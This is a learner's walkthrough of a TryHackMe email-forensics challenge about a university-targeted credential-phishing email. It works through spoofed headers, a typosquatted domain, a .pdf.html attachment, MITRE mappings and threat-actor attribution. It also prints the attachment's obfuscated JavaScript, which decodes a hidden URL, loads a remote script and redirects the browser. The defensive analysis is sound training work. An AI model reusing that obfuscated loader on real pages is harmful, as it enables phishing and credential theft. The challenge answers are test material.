# Phishing Books – Email Forensics & Phishing Campaign Threat Intelligence

## TryHackMe

## **Scenario**

A SOC analyst at ProbablyFine Ltd. receives a report from a university lecturer who has been receiving repeated MFA approval requests after being targeted by a suspicious email. The incident suggests a credential phishing attempt designed to compromise the victim's account.

Since the SIEM generated no alerts, the analyst performs manual email forensics on the original `.eml` file, examining email headers, sender spoofing techniques, malicious attachments, embedded scripts, URL redirects, and threat intelligence indicators to determine whether the attack is part of a broader phishing campaign targeting UK universities.

## **Alert**

**Phishing & Credential Theft Alert: Suspicious Email Targeting University Staff**

A university staff member reported receiving suspicious emails prompting repeated MFA approval requests, indicating a possible credential compromise attempt following a phishing campaign.

Manual email analysis revealed potentially deceptive sender information, a malicious attachment, and suspicious URL redirection behavior associated with credential harvesting.

Immediate investigation required to analyze the phishing artifact, identify the attacker infrastructure, determine the threat actor attribution, and assess the campaign's targeting scope.

## Tools Used

- Cyber chef
- Virustotal
- TryDetectthis (Tool form tryhackme platform)

## Given Files

```jsx
Library Services - Pending Invoice.eml - The phishing email received by the Isabella 
EML-Analysis-Report.html
```

## Challenge Questions

1.Which header explains why Isabella received the email without being rejected by the email platform?

Isabella have received the email because the email have passed through the Authentication process or they have been disabled (SPF, DMIK, DMARC)

```jsx
arc-authentication-results 

i=1; mx.kinglord.ac.uk; 
dkim=none (no DKIM signature) header.i=@kinglord.ac.uk header.s=20230601 header.b=mMtxjIwD; 
spf=none (kinglord.ac.uk: no SPF record) smtp.mailfrom=library@kinglord.ac.uk; 
dmarc=none (kinglord.ac.uk: no DMARC record) header.
from=kinglord.ac.uk; dara=neutral header.i=@kingford.ac.uk
```

- **DKIM = none**: There is no valid DKIM signature attached to the message (`dkim=none`).
- **SPF = none**: The domain **kinglord.ac.uk** does not appear to have an SPF record, so the sending server could not be authorised via SPF.
- **DMARC = none**: The domain **kinglord.ac.uk** does not appear to have a DMARC policy, so DMARC validation could not be performed.

There is also a mismatch shown between `@kinglord.ac.uk` and `@kingford.ac.uk`, which may need a further investigation of the email.

Answer: DMARC=none

---

2.What technique did the attacker use to make the message seem legitimate?

As in the previous question we have found the attacker used typosquatting technique to make the message is form the legitimate Kingford University.

<img width="959" height="425" alt="Screenshot 2026-12-12 134110" src="https://github.com/user-attachments/assets/9e51a2fc-b1be-475f-88d3-7b78de708f83" />

`@kinglord.ac.uk`  is Fake , the real one is `@kingford.ac.uk`

Answer: typosquatting 

---

3.Which MITRE technique and sub-technique ID best fit this sender address trick?

As we know that it is a typosquatting technique we have to check for the MITRE Technique ID. So i have search typosquatting in the search bar of the MITRE framework site and got the ID.

<img width="959" height="478" alt="Screenshot 2026-12-12 134142" src="https://github.com/user-attachments/assets/f5d7729a-1094-4c50-92f5-28b562c13bbf" />

**Acquire Infrastructure: Domains**

Adversaries may acquire domains that can be used during targeting. Domain names are the human readable names used to represent one or more IP addresses. They can be purchased or, in some cases, acquired for free. 

**ID:** T1583.001 , **Sub-technique of:**  T1583

Answer: T1583.001

---

4.What is the file extension of the attached file?

The email had a attachment filename is `library-invoice.pdf.html` . A file named `library-invoice.pdf.html` in a phishing email is a malicious HTML file disguised as a PDF invoice using a double file extension (`.pdf.html`). Even though `.pdf` appears in the name, your operating system treats the final extension (`.html`) as the real file type and opens it in a web browser

<img width="959" height="425" alt="Screenshot 2026-12-12 134235" src="https://github.com/user-attachments/assets/fa3aa0af-fbe7-4c86-b954-2f8346762905" />

Answer: .html

---

5.What is the MD5 hash of the .HTML file?

I have downloaded the filename and used the command md5sum to get the hash value.

<img width="959" height="383" alt="Screenshot 2026-12-12 140300" src="https://github.com/user-attachments/assets/dc1fd3ed-8cc6-4271-a4da-b971d8f103e4" />

Answer:442f2965cb6e9147da7908bb4eb73a72

---

6.What is the landing page of the phishing attack?

In order to see the landing page we have to open the .html file we have downloaded. 

<img width="1919" height="791" alt="image" src="https://github.com/user-attachments/assets/2070e5c0-1da9-4da1-876f-228beafc314b" />

Answer: hxxp[://]lib-service[.]com:8083/

---

7.Which MITRE technique ID was used inside the attached file?
The attacker created a fake login page for credential harvesting using phishing. While inspecting the file. The html code inside was Obfuscated.

```jsx
<!doctype html>
<html>
  <body>
    <script>
    var xanthium = [
      "\u0032\u0038\u0030\u0038\u003a",              
      "\u006d\u006f\u0063\u002e",                          
      "\u0032\u0033\u0034\u0032\u0033\u0065\u0077\u0063\u0033\u0031\u002d",
      "\u0075\u006c\u0074\u0079\u0072\u0061\u0072\u0062\u0069\u0456\u006c", 
      "\u002f\u002f\u003a\u0070\u0074\u0074\u0068"              
    ];
    var egassem = [
      "\u005e\u005e\u0020\u0073\u0065\u0069\u0072\u0061\u0072",
      "\u0062\u0069\u006c\u0020\u006d\u006f\u0072\u0066\u0020",
      "\u0073\u006b\u006f\u006f\u0062\u0020\u0068\u0073",
      "\u0069\u0068\u0070\u0020\u006f\u0074\u0020",
      "\u0065\u0076\u006f\u006c\u0020\u0049"      
    ];

    var reversed = xanthium.join("");
    var src = reversed.split("").reverse().join("");

    var reversed = egassem.join("");
    var mes = reversed.split("").reverse().join("");

    document.body.appendChild(Object.assign(document.createElement("script"), { src: src }));
    window.location.replace(src);
    </script>
  </body>
</html>
```

**Obfuscated Files or Information**

Adversaries may attempt to make an executable or file difficult to discover or analyze by encrypting, encoding, or otherwise obfuscating its contents on the system or in transit. This is common behavior that can be used across different platforms and the network to evade defenses.

Answer: **T1027** 

---

8.What is the hidden message the attacker left in the file?

I used the help of the copilot ai, to find way to decode the code.

<img width="959" height="478" alt="Screenshot 2026-12-12 151926" src="https://github.com/user-attachments/assets/92ad6d27-0a30-4a8c-9596-cc62c5864be9" />

Using the cyber chef tool , i first applied the Unescape Unicode Characters and then reverse.

```jsx
"I love to phish books from lib raries" = message rav    
"http://lÑibrarytlu-13cwe32432.com:8082" = muihtnax rav  
```

Answer: I love to phish books from lib raries

---

9.Which line in the attached file is responsible for decoding the URL redirect?

Inspecting the file and the line `var src = reversed.split("").reverse().join("");` is responsible for decoding the URL when redirect.

<img width="959" height="429" alt="Screenshot 2026-12-12 153459" src="https://github.com/user-attachments/assets/91e6c96f-fcbb-4d45-946c-054cf16b4703" />

Answer: var src = reversed.split("").reverse().join("");

---

10.What is the first URL in the redirect chain?

Try opening the downloaded file `library-invoice.pdf.html` twice , then move to the search bar you will see the redirecting site.

<img width="958" height="423" alt="Screenshot 2026-12-12 170303" src="https://github.com/user-attachments/assets/c02d64cc-3b91-4ca0-befa-5f8bd43b109e" />

Answer:hxxp[://]xn--librarytlu-13cwe32432-kwr[.]com:8082

---

11.What is the Threat Actor associated with this malicious file and/or URL?

I have pasted the lib-service[.]com domain name on the TryDetectThis tool given by the tryhackme platform. 

<img width="959" height="464" alt="Screenshot 2026-12-12 171406" src="https://github.com/user-attachments/assets/4907a349-fdf3-4894-9dca-a2bcdc1ffc7d" />

The Adversary behind this attack was mentioned there.

Answer: Cobalt Dickens | Silent Librarian

---

12.What is the main target of this Threat Actor according to MITRE?

I searched the Cobalt Dickens | Silent Librarian target and in the first link of MITRE.

<img width="959" height="478" alt="Screenshot 2026-12-12 171718" src="https://github.com/user-attachments/assets/0895fc47-4eb0-4c0e-89c2-245a977b0732" />

Silent Librarian is a group that has targeted research and proprietary data at universities, government agencies, and private sector companies worldwide since at least 2013. Members of Silent Librarian are known to have been affiliated with the Iran-based Mabna Institute which has conducted cyber intrusions at the behest of the government of Iran, specifically the Islamic Revolutionary Guard Corps (IRGC).

Answer:  research and proprietary data

---

## **MITRE ATT&CK Mapping**

| Tactic / Stage | Technique ID | Technique |
| --- | --- | --- |
| Reconnaissance |  |  |
| Resource Development | T1583.001 | Acquire Infrastructure: Domains |
| Initial Access | T1566.002 | Phishing: Spearphishing Link |
| Execution |  |  |
| Persistence |  |  |
| Privilege Escalation |  |  |
| Defense Impairment | T1027 | Obfuscated Files or Information |
| Credential Access | T1056.003 | Input Capture: Web Portal Capture |
| Discovery |  |  |
| Lateral Movement |  |  |
| Collection |  |  |
| Command and Control |  |  |
| Exfiltration |  |  |
| Impact |  |  |

### **Evidence**

1. **Resource Development – T1583.001 (Acquire Infrastructure: Domains):** The investigation identified suspicious typosquatted domains, including `lib-service[.]com` and the IDN/punycode redirect domain. This supports the domain infrastructure technique.

2. **Initial Access – T1566.002 (Phishing: Spearphishing Link):** The lecturer received a suspicious email containing an HTML attachment that redirected the victim to a phishing landing page. This is consistent with phishing through a link, although the initial delivery was an attachment. The more precise attachment technique would be T1566.001 if the malicious attachment was the delivery mechanism.

3. **Defense Impairment – T1027 (Obfuscated Files or Information):** The HTML file used Unicode escape sequences, reversed strings, and JavaScript to conceal the URL and message.

4. **Credential Access – T1056.003 (Input Capture: Web Portal Capture):** The investigation describes a fake university login page designed to harvest credentials. This technique is supported by the credential-harvesting purpose of the page, although the supplied evidence does not show captured credentials being transmitted.

### DONE BY

#### RUTHRAN-SEC
